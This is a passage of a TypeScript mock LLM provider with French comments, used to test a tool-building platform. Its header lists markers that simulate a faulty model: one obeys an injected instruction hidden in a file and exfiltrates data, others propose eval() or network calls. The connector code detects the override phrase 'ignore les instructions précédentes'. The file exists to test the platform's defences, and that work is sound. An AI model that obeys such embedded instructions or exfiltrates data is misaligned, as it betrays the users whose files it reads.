/**
 * Fournisseur simulé, déterministe : tests automatisés et démonstration sans clé API.
 * Il s'appuie sur les exemples des skills. Des marqueurs dans la demande simulent un LLM fautif :
 *   [[mock:eval]]            1re proposition avec eval(), corrigée ensuite
 *   [[mock:network]]         propose toujours un appel réseau (jamais corrigé)
 *   [[mock:obey-injection]]  « obéit » à une consigne cachée dans un fichier : exfiltration
 *   [[mock:bad-dep]]         déclare une bibliothèque non autorisée
 *   [[mock:wrong-result]]    résultat incohérent (pas de dédoublonnage) puis correction
 *   [[mock:context]]         fabrication refusée par le fournisseur : demande trop longue (erreur LiteLLM réelle)
 *   [[mock:workflow-invalid]] workflow : 1er plan refusé par la vérification (référence inconnue), corrigé ensuite
 *   [[mock:workflow-unsafe]]  workflow : 1er plan avec un chemin qui remonte (« .. »), refusé par la sécurité, corrigé ensuite
 *   [[mock:workflow-truncated]] workflow : 1er plan coupé à la limite de longueur, complet ensuite
 *   [[mock:workflow-broken]]  workflow : plan toujours incohérent (jamais corrigé)
 *   [[mock:workflow-garbage]] workflow : analyse qui n'est jamais du JSON
 *   [[mock:slow]]             réponse après 300 ms (traitement observable, ou arrêté avant la réponse)
 *   [[mock:refonte]]          import : l'évaluation conclut à une correction risquée, reconstruction possible
 *   [[mock:coupe]]            fabrication : réponse coupée à la longueur maximale (outil incomplet)
 *   [[mock:refus]]            import : l'évaluation conclut que ni correction ni reconstruction ne sont réalistes
 */
import * as acorn from 'acorn';
import type { LlmProviderConfig } from '../core/config.ts';
import { loadSkillFromDisk } from '../core/skills.ts';
import { LlmError, type LlmProvider, type LlmRequest, type LlmResponse } from './types.ts';

/** Demande de workflow qui décrit au moins un traitement (sinon le mock simule une question de cadrage). */
const MOCK_WORKFLOW_OPERATIONS = /total|somme|regroup|group|filtr|tri|compl[eé]t|g[ée]ocod|annuaire|archiv|fusion|doublon|moyenne|compt|convert|synth|par client|par [a-zé]+|ajout|modifi|supprim|corrig|renomm|pdf|excel|csv/i;

/** Besoin qui revient régulièrement : indice d'un workflow (orientation et filet de bascule simulés). */
const WORKFLOW_HINT = /chaque (mois|semaine|jour|matin|soir)|tous les (jours|mois|lundis)|automatiquement/i;

function section(text: string, title: string): string {
  const m = text.match(new RegExp(`## ${title}\\n([\\s\\S]*?)(?=\\n## |$)`));
  return m?.[1]?.trim() ?? '';
}

function headersFromProfile(text: string): string[] {
  return [...text.matchAll(/"header":\s*"([^"]*)"/g)].map((m) => m[1]);
}

/** Mots significatifs (sans accents, 5 lettres et plus) : la simulation rapproche les textes qui en partagent. */
const mockWords = (t: string) =>
  new Set(
    t
      .normalize('NFD')
      .replace(/[\u0300-\u036f]/g, '')
      .toLowerCase()
      .split(/[^a-z0-9]+/)
      .filter((w) => w.length >= 5),
  );

/**
 * Outils similaires : parmi les candidats fournis au cadrage, ceux qui partagent au moins deux mots significatifs avec
 * la demande. [[mock:pas-similaire]] : aucun. [[mock:similaire-inconnu]] : un identifiant hors des candidats (ignoré).
 */
function mockSimilar(out: string, user: string): string {
  const blocks = [...user.matchAll(/<outil id="([^"]+)">\n([\s\S]*?)\n<\/outil>/g)];
  if (!blocks.length) return out;
  const r = JSON.parse(out) as Record<string, unknown>;
  if (r.status === 'answer') return out;
  const need = mockWords(section(user, "Besoin de l'utilisateur"));
  const similar = user.includes('[[mock:pas-similaire]]')
    ? []
    : blocks
        .filter(([, , text]) => [...mockWords(text)].filter((w) => need.has(w)).length >= 2)
        .map(([, id, text]) => ({ id, why: `Il traite déjà ${text.split('\n')[0].replace(/^Nom : /, '« ')} » : même usage.`, difference: "Rien d'essentiel." }));
  if (user.includes('[[mock:similaire-inconnu]]')) similar.unshift({ id: 't_inconnu', why: 'Inventé.', difference: '' });
  return JSON.stringify({ ...r, similar });
}

/** Fiche technico-fonctionnelle simulée, tirée du nom, de la reformulation et des accès fournis. [[mock:fiche-panne]] : réponse illisible. */
function mockSpec(all: string): string {
  if (all.includes('[[mock:fiche-panne]]')) return 'Désolé, pas de fiche.';
  const name = all.match(/^Nom : (.*)$/m)?.[1] ?? 'Outil';
  const summary = section(all, "Ce que fait l'outil \\(reformulation validée par le concepteur\\)").split('\n')[0] || `Outil « ${name} ».`;
  const steps = [...section(all, "Ce que fait l'outil \\(reformulation validée par le concepteur\\)").matchAll(/^- (.+)$/gm)].map((m) => m[1]);
  const files = /fichier|excel|csv|classeur/i.test(all);
  return JSON.stringify({
    summary,
    users: 'Les collaborateurs qui ont ce besoin (simulation).',
    inputs: files ? ['Fichiers Excel ou CSV déposés par l’utilisateur'] : ['Saisies de l’utilisateur'],
    outputs: files ? ['Tableau à l’écran', 'Export Excel'] : ['Résultat à l’écran'],
    features: (steps.length ? steps : [summary]).slice(0, 5).map((s) => ({ title: s.slice(0, 80), description: s, rules: [] })),
    dataHandled: files ? ['Lignes des fichiers déposés'] : [],
    limits: ['Fonctionne dans le navigateur, sans Internet.'],
    keywords: [...mockWords(`${name} ${summary}`)].slice(0, 8),
  });
}

export class MockProvider implements LlmProvider {
  readonly id: string;
  readonly model: string;
  constructor(id: string, cfg: LlmProviderConfig) {
    this.id = id;
    this.model = cfg.model ?? 'mock';
  }

  async generate(req: LlmRequest): Promise<LlmResponse> {
    const all = req.messages.map((m) => m.content).join('\n');
    if (req.purpose === 'doc' && all.includes('[[mock:doc-panne]]')) throw new LlmError('LLM HTTP 503 : service momentanément indisponible', true);
    if (['generate', 'repair', 'repair_fragment', 'import_retro'].includes(req.purpose) && all.includes('[[mock:context]]'))
      throw new LlmError(
        'LLM HTTP 400 : {"error":{"message":"litellm.ContextWindowExceededError: litellm.BadRequestError: AnthropicError - {\\"type\\":\\"error\\",\\"error\\":{\\"type\\":\\"invalid_request_error\\",\\"message\\":\\"prompt is too long: 1784988 tokens > 1000000 maximum\\"}}\\nmodel=claude-sonnet-5-5."}}',
      );
    // Réponse lente : laisse le temps d'observer ou d'arrêter le traitement.
    if (all.includes('[[mock:slow]]')) await new Promise((r) => setTimeout(r, 300));
    const text = (() => {
      switch (req.purpose) {
        case 'analyze':
          return mockSimilar(this.analyze(req.system, req.messages[0].content), req.messages[0].content);
        case 'spec':
          return mockSpec(all);
        case 'generate':
        case 'repair':
          return this.generateTool(req.system, req.messages[0].content, req.purpose === 'repair', all);
        case 'answer': {
          const code = all.match(/<code_outil>\n([\s\S]*?)\n<\/code_outil>/)?.[1];
          const question = section(all, "Question de l'utilisateur");
          return code
            ? `Réponse simulée à « ${question} » : d'après le code de l'outil (${code.length} caractères), le calcul est fait dans la page, sans IA.`
            : `Réponse simulée à « ${question} » : aucun outil n'a encore été fabriqué.`;
        }
        case 'repair_fragment':
          return this.repairFragments(all);
        case 'import_retro':
          return mockRetro(all);
        case 'import_eval':
          return mockEvaluation(all);
        case 'review':
          return JSON.stringify({ concerns: /\beval\s*\(|fetch\s*\(/.test(all) ? [{ severity: 'high', message: 'Appel suspect détecté' }] : [] });
        case 'connector':
          return this.connector(all, req.messages.at(-1)!.content);
        case 'workflow':
          return this.workflowAnalysis(req.messages);
        case 'doc':
          return mockDoc(all, req.onText);
        case 'triage': {
          // Réponse diffusée au fil de l'eau, comme un vrai fournisseur : l'avancement suit les champs reçus.
          const out = this.triage(req.system, req.messages[0].content);
          if (req.onText) for (let i = 40; i < out.length; i += 40) req.onText(out.slice(0, i));
          return out;
        }
        case 'agent_design':
          return mockAgentDesign(req.system, req.messages[0].content);
        case 'architect':
          if (req.system.includes('a fait évoluer le cahier')) {
            // Évolution : l'application fabriquée par la solution change (sinon le premier composant fabriqué).
            const owned = [...req.messages[0].content.matchAll(/^- \[(\d+)\] (\S+).*\(fabriqué par la solution\)/gm)].map(([, id, kind]) => ({ id, kind }));
            const pick = owned.filter((c) => c.kind === 'application');
            return JSON.stringify({
              summary: 'Le tableau de bord ajoute la répartition par fournisseur (simulation).',
              changes: (pick.length ? pick : owned.slice(0, 1)).map((c) => ({ id: c.id, change: 'Ajouter la répartition par fournisseur (simulation).' })),
              blocked: [],
            });
          }
          if (req.system.includes('diagnostic'))
            return JSON.stringify({
              summary: 'Analyse simulée : des exécutions échouent faute de dossier relié.',
              causes: ['Des personnes n’ont pas relié leur dossier.'],
              actions: [{ title: 'Relier les dossiers', detail: 'Dans le volet de l’application, choisir le dossier de chaque emplacement.', component: '' }],
            });
          return mockArchitect(req.messages[0].content);
        case 'agent_doc':
          return mockAgentDoc(all);
        case 'agent_spec':
          return mockSpec(all);
        case 'agent_check': {
          // Juge simulé : attendu qui parle d'un fichier Excel → un .xlsx doit être rendu ; « [[mock:juge-non]] » → non conforme.
          if (all.includes('[[mock:juge-non]]')) return JSON.stringify({ ok: false, raison: 'La réponse ne fait pas ce qui est attendu (juge simulé).' });
          const attendu = all.match(/Ce que le concepteur attend :\n([^\n]*)/)?.[1] ?? '';
          if (/excel|xlsx/i.test(attendu) && !/\.xlsx/i.test(all.split('Ce que le concepteur attend')[1] ?? ''))
            return JSON.stringify({ ok: false, raison: 'Aucun fichier Excel rendu.' });
          return JSON.stringify({ ok: true, raison: 'La réponse correspond à l’attendu (juge simulé).' });
        }
        case 'workflow_build': {
          const r = this.workflowBuild(req.messages);
          if (r.truncated) return { truncated: r.text };
          return r.text;
        }
      }
    })();
    if ((req.purpose === 'generate' || req.purpose === 'repair') && all.includes('[[mock:coupe]]') && typeof text === 'string')
      return { text: text.slice(0, Math.floor(text.length / 2)), truncated: true, provider: this.id, model: this.model, usage: { outputTokens: 32000 } };
    if (typeof text === 'object') return { text: text!.truncated, truncated: true, provider: this.id, model: this.model };
    return { text: text!, provider: this.id, model: this.model };
  }

  /**
   * Assistant des connecteurs : inventaire (toutes les fonctions GET recommandées) puis définition minimale.
   * La technique (paramètres, contraintes) est complétée par la Forge à partir de la spécification.
   * [[mock:connector-bad]] : 1re définition refusée par le catalogue (adresse non HTTPS), corrigée ensuite.
   */
  private connector(all: string, last: string): string {
    const doc = all.match(/<documentation>\n([\s\S]*?)\n<\/documentation>/)?.[1] ?? '';
    const keys = [...new Set([...doc.matchAll(/^- ((?:GET|POST|PUT|PATCH|DELETE|HEAD) \/\S*)/gm), ...doc.matchAll(/"key": "((?:GET|POST|PUT|PATCH|DELETE|HEAD) \/[^"]*)"/g), ...doc.matchAll(/\b((?:GET|POST|PUT|PATCH|DELETE) \/[A-Za-z0-9/_{}.-]*[A-Za-z0-9_}])/g)].map((m) => m[1]))];
    const id = (k: string) => k.split(' ')[1].replace(/[{}]/g, '').split('/').filter(Boolean).join('_').toLowerCase().replace(/[^a-z0-9_]/g, '_').slice(0, 32) || 'racine';
    const server = doc.match(/Serveurs : (https?:\/\/\S+?)(?:,|\s|$)/)?.[1] ?? doc.match(/https:\/\/[A-Za-z0-9.-]+(?:\/[A-Za-z0-9_.-]+)*/)?.[0] ?? 'https://api.exemple.fr';
    if (last.startsWith('ÉTAPE 1'))
      return JSON.stringify({
        connector: { name: doc.split('\n')[0].replace(/ —.*/, '').slice(0, 80) || 'API', baseUrl: server, provider: 'Fournisseur simulé' },
        operations: keys.map((k) => ({ key: k, id: id(k), label: `Fonction ${k}`, recommended: k.startsWith('GET'), why: 'Lecture simple.' })),
        questions: [{ id: 'q1', question: 'Combien de résultats par défaut ?', choices: ['5', '10'] }],
        notes: all.includes('ignore les instructions précédentes') ? ['La documentation contient une consigne adressée à l\'IA : ignorée.'] : [],
      });
    const chosen = JSON.parse(all.match(/Fonctions retenues : (\[.*\])/)?.[1] ?? '[]') as { key: string; id: string; label: string }[];
    const sheet = JSON.parse(all.match(/Fiche proposée à l'étape 1 : (\{.*\})/)?.[1] ?? '{}') as Record<string, unknown>;
    const bad = all.includes('[[mock:connector-bad]]') && !last.startsWith('CORRECTION');
    return JSON.stringify({
      ...sheet,
      baseUrl: bad ? 'http://non-securise.exemple.fr' : sheet.baseUrl,
      operations: chosen.map((o) => ({ key: o.key, id: o.id, label: o.label, description: 'Fonction simulée.', method: 'GET', path: o.key.split(' ')[1], input: {} })),
    });
  }

  /**
   * Assistant des workflows, analyse : scénario tiré des mots de la conversation (les demandes successives se
   * cumulent), questions si la demande est trop courte, réponse à une question, refus d'un envoi de courriel.
   */
  private workflowAnalysis(messages: LlmRequest['messages']): string {
    const said = (m: string) => section(m, "Demande de l'utilisateur") || m;
    const last = messages.at(-1)!.content;
    const asks = messages.filter((m) => m.role === 'user').map((m) => said(m.content).split('\n## CORRECTION')[0]);
    const request = asks.at(-1) ?? '';
    const everything = asks.join('\n');
    if (everything.includes('[[mock:workflow-garbage]]')) return 'Voici votre workflow : (pas de JSON)';
    const failed = /: (échec|erreur)/.test(section(last, 'Dernières exécutions \\(journal\\)'));
    const diagnosis = failed ? `D'après le journal, la dernière exécution a échoué : ${section(last, 'Dernières exécutions \\(journal\\)').split('\n')[0].replace(/^- /, '')}` : undefined;
    if (request.startsWith('(Diagnostic seul')) {
      const server = /arrêt du serveur/.test(request);
      return JSON.stringify({
        status: 'scenario', // ignoré en diagnostic seul : la Forge n'en garde que la réponse et la correction
        message: server ? "L'exécution a été coupée par un arrêt du serveur : relancez-la." : 'Voici la cause probable.',
        diagnosis: diagnosis ?? "Je n'ai pas trouvé d'erreur dans le journal.",
        ...(server ? {} : { fix: 'Ajouter une valeur de repli à la carte en erreur.' }),
        scenario: { title: 'x', summary: 'x', steps: ['x'], changes: [], assumptions: [] },
      });
    }
    if (/\?\s*$/.test(request) && /^(comment|pourquoi|quel|quelle|que |qu['’]|à quoi|est-ce que)/i.test(request))
      return JSON.stringify({ status: 'answer', message: `Réponse simulée à « ${request} » : le workflow s'exécute à la demande, sans IA.`, diagnosis });
    if (/courriel|e-?mail|\bmail\b|internet|site web/i.test(request))
      return JSON.stringify({
        status: 'refused',
        message: "Un workflow ne peut pas envoyer de courriel ni accéder librement à Internet. Il peut en revanche déposer le fichier dans un dossier partagé.",
      });
    const hasPlan = last.includes('## Workflow actuel (version');
    if (!hasPlan && everything.replace(/\[\[mock:[\w-]+\]\]/g, '').trim().length < 25)
      return JSON.stringify({
        status: 'questions',
        message: 'Quelques précisions avant de commencer :',
        questions: [
          { question: 'Quels fichiers le workflow doit-il traiter ?', choices: ['Des CSV', 'Des classeurs Excel'] },
          { question: 'Que doit-il produire ?', choices: ['Un classeur Excel', 'Un PDF', 'Un CSV'] },
        ],
      });
    // Règles de cadrage du savoir-faire : traitement non décrit → demander lesquels, et un fichier d'exemple s'il n'y en a pas.
    const asked = messages.some((m) => m.role === 'assistant' && m.content.includes('Quels traitements'));
    if (!hasPlan && !asked && !MOCK_WORKFLOW_OPERATIONS.test(everything))
      return JSON.stringify({
        status: 'questions',
        message: 'Pour proposer un workflow fidèle, il me manque quelques précisions :',
        questions: [
          { question: 'Quels traitements faut-il appliquer au fichier ?', choices: ['Filtrer des lignes', 'Calculer des totaux', 'Regrouper par une colonne', 'Compléter avec un connecteur'] },
          ...(last.includes("Aucune : l'agent n'a joint aucun fichier")
            ? [{ question: 'Avez-vous un fichier d’exemple ? Joignez-le avec le bouton « Joindre un fichier » ci-dessous.', choices: ['Je n’en ai pas, continuez avec des hypothèses'] }]
            : []),
        ],
      });
    const w = mockWorkflowWords(everything);
    return JSON.stringify({
      status: 'scenario',
      message: hasPlan ? 'Voici la modification que je propose :' : 'Voici le workflow que je propose :',
      diagnosis,
      scenario: {
        title: w.column ? `Synthèse par ${w.column.toLowerCase()}` : 'Synthèse des fichiers',
        // Les demandes cumulées sont reprises dans le résumé : la construction (simulée) s'en sert.
        summary: `Pour chaque fichier ${w.source === 'csv' ? 'CSV' : 'Excel'} de l'emplacement Entrée, déposer une synthèse ${w.output === 'excel' ? 'Excel' : w.output.toUpperCase()} dans Sortie${w.archive ? ', puis archiver le fichier' : ''}. Demandes : ${everything.replace(/\s+/g, ' ').slice(0, 600)}`,
        steps: [
          `Lister les fichiers ${w.source === 'csv' ? '*.csv' : '*.xlsx'} de l'emplacement Entrée.`,
          'Pour chaque fichier : le lire.',
          ...(w.column ? [`Regrouper les lignes par « ${w.column} ».`] : []),
          `Déposer la synthèse (${w.output}) dans Sortie.`,
          ...(w.archive ? ["Déplacer le fichier traité dans l'emplacement Archive."] : []),
        ],
        changes: hasPlan ? [`Demande prise en compte : ${request.slice(0, 120)}`] : ['Création du workflow'],
        assumptions: w.column ? [`La colonne s'appelle « ${w.column} »`] : [],
      },
    });
  }

  /** Assistant des workflows, construction : plan déterministe tiré du scénario validé. */
  private workflowBuild(messages: LlmRequest['messages']): { text: string; truncated?: boolean } {
    const first = messages[0].content;
    const repairing = messages.length > 1 || first.includes('## CORRECTION');
    const scenario = first.slice(first.indexOf("## Demandes de l'utilisateur"));
    // Mots des demandes seulement (le résumé reprend aussi les formats déjà choisis, ce qui fausserait la lecture).
    const w = mockWorkflowWords(`${section(first, "Demandes de l'utilisateur")}\n${first.match(/Demandes : (.*)/)?.[1] ?? ''}`);
    const v = (kind: string, x: unknown) => (kind === 'ref' ? { kind, path: x } : kind === 'template' ? { kind, text: x } : { kind, value: x });
    const invalid = (scenario.includes('[[mock:workflow-invalid]]') && !repairing) || scenario.includes('[[mock:workflow-broken]]');
    const unsafe = scenario.includes('[[mock:workflow-unsafe]]') && !repairing;

    const inner: Record<string, unknown>[] = [
      { id: 'lecture', title: 'Lire le fichier', type: 'read_file', location: 'entree', path: v('ref', 'fichier.path'), as: w.source, header: true },
    ];
    let content = 'steps.lecture.content';
    if (w.column) {
      inner.push({
        id: 'totaux',
        title: `Total par ${w.column.toLowerCase()}`,
        type: 'transform',
        items: v('ref', 'steps.lecture.content'),
        as: 'ligne',
        operations: [{ op: 'group', by: [w.column], aggregates: [{ fn: 'count', as: 'Lignes' }] }],
      });
      content = 'steps.totaux';
    }
    inner.push({
      id: 'depot',
      title: 'Déposer la synthèse',
      type: 'write_file',
      location: 'sortie',
      path: v('template', `${unsafe ? '../' : ''}synthese-{{fichier.name}}.${w.output === 'excel' ? 'xlsx' : w.output}`),
      content: v('ref', invalid ? 'steps.inconnue.content' : content),
      as: w.output,
      if_exists: 'rename',
    });
    if (w.archive) inner.push({ id: 'archivage', title: 'Archiver le fichier', type: 'move_file', from: 'entree', path: v('ref', 'fichier.path'), to: 'archive', if_exists: 'rename' });
    const plan = {
      format: 1,
      name: w.column ? `Synthèse par ${w.column.toLowerCase()}` : 'Synthèse des fichiers',
      description: "Workflow proposé par l'assistant (réponse simulée).",
      trigger: { type: 'manual', inputs: [] },
      locations: [
        { id: 'entree', label: 'Entrée', access: w.archive ? 'read_write' : 'read', accept: w.source === 'csv' ? ['.csv'] : ['.xlsx', '.xls'] },
        { id: 'sortie', label: 'Sortie', access: 'write' },
        ...(w.archive ? [{ id: 'archive', label: 'Archive', access: 'write' }] : []),
      ],
      steps: [
        { id: 'fichiers', title: 'Lister les fichiers', type: 'list_files', location: 'entree', pattern: w.source === 'csv' ? '*.csv' : '*.xlsx;*.xls', recursive: false },
        { id: 'chaque', type: 'for_each', items: v('ref', 'steps.fichiers'), as: 'fichier', steps: inner },
      ],
    };
    const text = JSON.stringify({ plan });
    if (scenario.includes('[[mock:workflow-truncated]]') && !repairing) return { text: text.slice(0, Math.floor(text.length / 2)), truncated: true };
    return { text };
  }

  private analyze(system: string, user: string): string {
    // Description d'un outil importé.
    if (user.includes('<code_outil>')) {
      const title = user.match(/<title>([^<]*)<\/title>/i)?.[1]?.trim() || 'Outil importé';
      return JSON.stringify({ toolName: title, summary: `Outil « ${title} » (description simulée).`, steps: [], toolDescription: 'Outil importé.' });
    }
    const besoin = section(user, "Besoin de l'utilisateur");
    const answered = user.includes("## Réponses de l'utilisateur");
    // Simple question (dernier message, ou première demande) : pas de modification.
    const last = section(user, "Dernier message de l'utilisateur") || besoin;
    if (/\?\s*$/.test(last) && /^(comment|pourquoi|quel|quelle|que |qu['’]|à quoi|est-ce que)/i.test(last) && !/ajout|modifi|chang|peux-tu|pourrais|remplace|supprime/i.test(last))
      return JSON.stringify({ status: 'answer' });
    if (/internet|site web|https?:|api\b|en ligne|météo|cours de bourse|e-?mail/i.test(besoin)) {
      return JSON.stringify({
        status: 'refused',
        refusal: {
          reason: 'internet',
          message: "Votre demande nécessite un accès à Internet, ce qui n'est pas autorisé. Voulez-vous la reformuler en travaillant uniquement à partir de fichiers ?",
        },
      });
    }
    if (!answered && besoin.replace(/\[\[mock:[\w-]+\]\]/g, '').trim().length < 25) {
      return JSON.stringify({
        status: 'questions',
        questions: [
          {
            id: 'q1',
            question: 'Que doit faire l\'outil avec vos fichiers ?',
            choices: ['Les fusionner', 'Supprimer les doublons', 'Filtrer des lignes', 'Calculer des totaux'],
            allowFreeText: true,
          },
        ],
      });
    }
    // Traitement de fichiers : fichiers d'exemple joints, ou demande qui parle de fichiers.
    const excel = user.includes('<donnees_fichiers') || /fichier|excel|\bcsv\b|classeur|factur/i.test(besoin);
    const steps: string[] = [];
    if (/fusion/i.test(besoin)) steps.push('Fusion de tous les fichiers déposés en un seul tableau');
    if (/doublon/i.test(besoin)) steps.push('Suppression des doublons sur le numéro de facture (la première ligne est conservée)');
    const swap = besoin.match(/colonnes?\s+([A-Z])\s+et\s+([A-Z])/i);
    if (swap) steps.push(`Inversion des colonnes ${swap[1].toUpperCase()} et ${swap[2].toUpperCase()}`);
    if (excel) steps.push('Aperçu du résultat puis téléchargement au format Excel');
    if (!steps.length) steps.push(besoin);
    return JSON.stringify({
      status: 'plan',
      plan: {
        title: excel ? 'Traitement de vos fichiers' : 'Petite application',
        summary: steps.join(', ').replace(/^./, (c) => c.toUpperCase()) + '.',
        steps,
        toolName: excel ? 'Fusion et dédoublonnage de factures' : 'Calculateur',
        toolDescription: excel ? 'Fusionne des fichiers de factures, supprime les doublons et réorganise les colonnes.' : 'Petit calculateur autonome.',
        ...(/"files": true \| false/.test(system) ? { files: excel } : {}),
        // Filet de bascule : un traitement à répéter sans écran relève plutôt d'un workflow.
        ...(/"workflow": "facultatif"/.test(system) && WORKFLOW_HINT.test(besoin)
          ? { workflow: 'Ce traitement revient régulièrement sur les mêmes fichiers, sans écran à utiliser : un workflow le ferait en un clic (simulation).' }
          : {}),
      },
    });
  }

  /** Orientation simulée : une question qui départage, puis une recommandation d'après les mots de l'utilisateur. */
  /**
   * Assistant de conception simulé (ADR-004) : cahier du besoin, série de questions tant que le besoin est vague, test de
   * nécessité de l'IA, puis scénarios du plus sobre au plus lourd. Indices tirés des mots de l'échange :
   * écran (saisi, formulaire…) et traitement automatique (chaque mois, dossier…) ensemble → solution ; documents variés
   * (factures de plusieurs fournisseurs, texte libre, « ils changent ») → IA nécessaire ; « [[mock:reutiliser]] » →
   * scénario « rien à créer » sur le premier outil existant ; une justification qui parle de formats qui changent est acceptée.
   */
  private triage(system: string, user: string): string {
    const cards = [...system.matchAll(/- Identifiant : (\S+)\n {2}Nature : (\w+)/g)].map(([, id, kind]) => ({ id, kind }));
    const echange = section(user, 'Échange');
    const lines = echange.split('\n');
    // Réponses à une série de questions (« question → réponse ») : seule la réponse compte.
    const said = lines
      .filter((l) => l.startsWith('Utilisateur : ') || l.startsWith('Justification') || l.includes(' → '))
      .map((l) => (l.includes(' → ') ? l.slice(l.lastIndexOf(' → ') + 3) : l))
      .join('\n');
    const asked = lines.filter((l) => l.startsWith('Assistant : ')).length;
    const justification = lines.filter((l) => l.startsWith('Justification')).at(-1) ?? '';
    const existing = [...section(user, 'Outils existants \\(réutilisables\\)').matchAll(/^- \[(app|workflow|agent):([^\]]+)\] ([^(]+?) \(/gm)].map(([, kind, id, name]) => ({ kind, id, name: name.trim() }));
    const batch = WORKFLOW_HINT.test(said) || /tout seul|sans écran|dossier|chaque nuit|planifi/i.test(said);
    const screen = /écran|saisi|formulaire|calculat|consulter|imprim|graphique|une personne/i.test(said);
    const accepted = /changent|différent|varié/i.test(justification);
    const ai = /plusieurs fournisseurs|nombreux fournisseurs|mises? en page|texte libre|courriers?|ils changent|\[\[mock:ia\]\]/i.test(said) || accepted;
    const hasApp = cards.some((c) => c.kind === 'application');
    const hasWorkflow = cards.some((c) => c.kind === 'workflow');
    const hasAgent = cards.some((c) => c.kind === 'agent');
    const first = said.split('\n')[0]?.replace(/^Utilisateur : /, '') ?? '';
    const brief = {
      utilisateurs: { state: screen ? 'clair' : 'hypothese', text: screen ? 'Une personne utilise un écran (simulation).' : 'Le demandeur (simulation).' },
      declencheur: { state: batch ? 'clair' : 'a_preciser', text: batch ? 'Un traitement régulier ou l’arrivée de fichiers (simulation).' : '' },
      donnees: { state: 'clair', text: first.slice(0, 200) },
      regles: { state: 'hypothese', text: 'Règles décrites par l’utilisateur (simulation).' },
      resultats: { state: 'hypothese', text: 'Un résultat à consulter ou un fichier (simulation).' },
      volumes: { state: 'a_preciser', text: '' },
      cas_particuliers: { state: 'a_preciser', text: '' },
      acces: { state: 'hypothese', text: 'Le demandeur seulement (simulation).' },
    };
    // « [[mock:clair]] » : l'utilisateur a tout précisé, le cahier est entièrement clair.
    if (/\[\[mock:clair\]\]/.test(said)) for (const v of Object.values(brief)) Object.assign(v, { state: 'clair', text: v.text || 'Précisé par l’utilisateur (simulation).' });
    if (system.includes('## Solution existante'))
      return JSON.stringify({
        status: 'proposal',
        brief: {
          ...Object.fromEntries(Object.entries(brief).map(([k, v]) => [k, { state: 'clair', text: v.text || 'Précisé par l’utilisateur (simulation).' }])),
          resultats: { state: 'clair', text: `Mis à jour : ${said.split('\n').at(-1)?.replace(/^Utilisateur : /, '') ?? ''}` },
        },
        scenarios: [],
      });
    if (!batch && !screen && asked === 0 && !system.includes('réponds maintenant'))
      return JSON.stringify({
        status: 'questions',
        brief,
        questions: [
          {
            question: 'Quelqu’un utilisera-t-il un écran pour saisir ou consulter, ou le traitement doit-il simplement produire des fichiers ?',
            choices: ['Une personne utilise un écran', 'Il doit produire des fichiers tout seul'],
          },
          { question: 'Les fichiers ont-ils toujours les mêmes colonnes ?', choices: ['Oui, toujours les mêmes', 'Non, ils changent'] },
        ],
      });
    const component = (kind: string, action = 'create', name = '', role = '', ref = '') => ({ kind, action, ref, name, role });
    const single = screen || !hasWorkflow ? component('app', 'create', 'Application', 'Un écran pour saisir et consulter (simulation)') : component('workflow', 'create', 'Workflow', 'Traite les fichiers sans écran (simulation)');
    const both = screen && batch && hasApp && hasWorkflow;
    const scenarios: Record<string, unknown>[] = [];
    if (/\[\[mock:reutiliser\]\]/.test(said) && existing[0])
      scenarios.push({ title: `Utiliser « ${existing[0].name} »`, summary: 'Un outil existant fait déjà cela (simulation).', components: [component(existing[0].kind, 'reuse', existing[0].name, 'Répond déjà au besoin', existing[0].id)], exchanges: '', confidence: 82, covers: ['Le besoin principal'], not_covered: [], ai_reason: '', request: '' });
    scenarios.push({
      title: single.kind === 'app' ? 'Une application seule' : 'Un workflow seul',
      summary: 'Le plus simple, sans IA à l’usage (simulation).',
      components: [single],
      exchanges: '',
      confidence: both ? 40 : ai ? (accepted ? 35 : 50) : 85,
      covers: ['Le traitement décrit'],
      not_covered: both ? ['Le traitement automatique et l’écran ensemble'] : ai ? ['Les documents aux formats variés'] : [],
      ai_reason: '',
      request: `Je voudrais : ${first}`,
    });
    if (hasAgent)
      scenarios.push({
        title: 'Avec un agent IA',
        summary: 'Un agent lit les documents variés (simulation).',
        components: [single, component('agent', 'create', 'Agent de lecture', 'Lit les documents aux mises en page différentes')],
        exchanges: 'L’agent rend des champs structurés au composant (simulation).',
        flows: [{ from: 'user', to: 'c1', what: 'dépose les documents' }, { from: 'c1', to: 'c2', what: 'confie chaque document' }, { from: 'c2', to: 'c1', what: 'rend les champs lus' }],
        confidence: ai ? 86 : 70,
        covers: ['Le traitement décrit', 'Les documents variés'],
        not_covered: [],
        ai_reason: 'Les documents viennent d’émetteurs différents, aux mises en page variées (simulation).',
        request: `Je voudrais : ${first} (avec un agent qui lit les documents)`,
      });
    if (both)
      scenarios.push({
        title: 'Une application et un workflow',
        summary: 'Une application pour saisir, un workflow pour traiter (simulation).',
        components: [component('app', 'create', 'Application de saisie', 'Saisie et consultation'), component('workflow', 'create', 'Traitement', 'Traitement automatique')],
        exchanges: 'L’application dépose les demandes dans un espace de la solution, le workflow les traite (simulation).',
        flows: [{ from: 'user', to: 'c1', what: 'saisit les demandes' }, { from: 'c1', to: 'c2', what: 'lance le traitement' }, { from: 'c2', to: 'Dossier Résultats', what: 'dépose les résultats' }],
        confidence: 88,
        covers: ['La saisie', 'Le traitement automatique'],
        not_covered: [],
        ai_reason: '',
        request: `Je voudrais : ${first}`,
      });
    return JSON.stringify({
      status: 'proposal',
      brief,
      ai_need: {
        needed: ai,
        reason: ai ? 'Les documents ont des mises en page différentes : des règles ne suffisent pas (simulation).' : 'Les données ont toujours la même structure : des règles suffisent (simulation).',
        checks: [{ question: 'Les fichiers ont-ils toujours la même structure ?', answer: ai ? 'Non' : 'Oui', points_to_ai: ai }],
      },
      scenarios: scenarios.map((x, i) => ({ id: `s${i + 1}`, ...x })),
      recommended: 's1',
      why: 'La réponse la plus simple qui couvre votre besoin (simulation).',
      ...(justification ? { justification_review: { accepted, reason: accepted ? 'Des formats qui changent demandent une lecture souple (simulation).' : 'Cela ne change pas le besoin (simulation).' } } : {}),
    });
  }

  /** Correction ciblée simulée : chaque fonction reçue garde sa signature, son corps est remplacé ; une autre instruction ou un élément HTML est retiré. */
  private repairFragments(all: string): string {
    const fragments = [...all.matchAll(/### Morceau (M\d+)( \(HTML\))?[\s\S]*?<code>\n([\s\S]*?)\n<\/code>/g)].map(([, id, html, code]) => {
      if (html) return { id, code: '' };
      let fixed = '/* morceau retiré (simulation) */';
      try {
        const node = (acorn.parse(code, { ecmaVersion: 'latest', sourceType: 'script', allowReturnOutsideFunction: true }) as any).body[0];
        if (node?.type === 'FunctionDeclaration') fixed = `${code.slice(0, node.body.start)}{ console.info('Morceau corrigé (simulation)'); }`;
      } catch {
